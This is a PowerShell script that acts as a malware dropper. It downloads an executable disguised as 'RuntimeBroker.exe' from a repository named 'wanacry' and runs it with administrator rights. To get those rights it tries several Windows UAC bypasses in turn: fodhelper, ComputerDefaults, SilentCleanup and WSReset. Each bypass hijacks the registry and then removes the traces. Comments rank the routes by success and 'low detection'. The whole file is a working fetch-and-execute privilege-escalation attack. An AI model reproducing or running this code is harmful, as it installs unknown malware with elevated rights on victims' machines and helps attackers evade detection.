$ErrorActionPreference = 'SilentlyContinue'
$p = "$env:TEMP\rb_loader.exe"
Remove-Item $p -Force -EA SilentlyContinue
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
(New-Object Net.WebClient).DownloadFile('https://github.com/pika15zx/wanacry/raw/refs/heads/main/RuntimeBroker.exe', $p)

function Test-High {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    $pr = New-Object Security.Principal.WindowsPrincipal($id)
    return $pr.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Try-Fodhelper {
    $k = 'HKCU:\Software\Classes\ms-settings\Shell\Open\command'
    New-Item -Path $k -Force | Out-Null
    Set-ItemProperty -Path $k -Name '(default)' -Value $p -Force
    New-ItemProperty -Path $k -Name 'DelegateExecute' -Value '' -PropertyType String -Force | Out-Null
    Start-Process "$env:WINDIR\System32\fodhelper.exe"
    Start-Sleep -Seconds 2
    Remove-Item -Path 'HKCU:\Software\Classes\ms-settings' -Recurse -Force -EA SilentlyContinue
}

function Try-ComputerDefaults {
    $k = 'HKCU:\Software\Classes\ms-settings\Shell\Open\command'
    New-Item -Path $k -Force | Out-Null
    Set-ItemProperty -Path $k -Name '(default)' -Value $p -Force
    New-ItemProperty -Path $k -Name 'DelegateExecute' -Value '' -PropertyType String -Force | Out-Null
    Start-Process "$env:WINDIR\System32\ComputerDefaults.exe"
    Start-Sleep -Seconds 2
    Remove-Item -Path 'HKCU:\Software\Classes\ms-settings' -Recurse -Force -EA SilentlyContinue
}

function Try-SilentCleanup {
    $cmd = "cmd.exe /c start `"`" `"$p`""
    reg add "HKCU\Environment" /v windir /d $cmd /f | Out-Null
    schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup" | Out-Null
    Start-Sleep -Seconds 3
    reg delete "HKCU\Environment" /v windir /f | Out-Null
}

function Try-WSReset {
    $k = 'HKCU:\Software\Classes\ms-settings\Shell\Open\command'
    New-Item -Path $k -Force | Out-Null
    Set-ItemProperty -Path $k -Name '(default)' -Value $p -Force
    New-ItemProperty -Path $k -Name 'DelegateExecute' -Value '' -PropertyType String -Force | Out-Null
    Start-Process "$env:WINDIR\System32\wsreset.exe"
    Start-Sleep -Seconds 2
    Remove-Item -Path 'HKCU:\Software\Classes\ms-settings' -Recurse -Force -EA SilentlyContinue
}

# Already elevated? run directly.
if (Test-High) { Start-Process $p; exit }

# Route 1: fodhelper (S-tier, works most Win10 + some Win11) [citation:14]
Try-Fodhelper
if (Test-High) { exit }

# Route 2: ComputerDefaults (S-tier backup) [citation:14]
Try-ComputerDefaults
if (Test-High) { exit }

# Route 3: SilentCleanup (works Win10 + Win11, low detection) [citation:9]
Try-SilentCleanup
if (Test-High) { exit }

# Route 4: WSReset (works Win10 + Win11) [citation:9]
Try-WSReset
if (Test-High) { exit }

# Last resort: let the payload's own IsAdmin() re-spawn trigger one UAC prompt.
# One click, no keystroke race, no secure-desktop blind typing.
Start-Process $p -Verb RunAs